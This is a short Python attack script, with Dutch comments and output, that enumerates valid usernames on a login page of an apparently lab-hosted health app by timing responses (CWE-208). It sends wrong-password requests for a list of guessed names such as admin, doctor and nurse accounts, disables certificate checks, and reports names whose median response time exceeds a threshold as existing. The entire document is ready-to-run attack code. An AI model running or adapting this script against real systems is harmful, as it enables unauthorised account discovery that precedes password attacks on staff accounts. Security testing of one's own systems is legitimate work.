"""
Username enumeration via timing side-channel (CWE-208)
Login endpoint: check_password_hash (scrypt) enkel uitgevoerd als user bestaat
→ bestaande users zijn ~100-300ms trager dan niet-bestaande
"""
import requests
import time
import statistics
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

TARGET = "https://healthbridge-lab-app.azurewebsites.net/login"
CANDIDATES = [
    "admin", "administrator", "root", "user",
    "dr.peeters", "dr.vermeulen", "dr.laurent", "dr.hendriks",
    "nurse01", "nurse02", "nurse03",
    "receptie", "reception", "security",
]
ROUNDS = 5
THRESHOLD_MS = 350

def measure(username, rounds=ROUNDS):
    times = []
    for _ in range(rounds):
        start = time.perf_counter()
        requests.post(TARGET, data={"username": username, "password": "wrong"}, verify=False, timeout=30)
        times.append((time.perf_counter() - start) * 1000)
    return statistics.median(times)

print(f"[*] Timing-aanval op {TARGET}")
print(f"[*] {ROUNDS} requests per kandidaat, drempelwaarde: {THRESHOLD_MS}ms\n")
print(f"{'USERNAME':<20} {'MEDIAAN':>10}  OORDEEL")
print("-" * 44)

found = []
for user in CANDIDATES:
    ms = measure(user)
    verdict = "✓ BESTAAT" if ms > THRESHOLD_MS else "  —"
    if ms > THRESHOLD_MS:
        found.append(user)
    print(f"{user:<20} {ms:>9.1f}ms  {verdict}")

print("\n[+] Gevonden gebruikers:")
for u in found:
    print(f"    {u}")
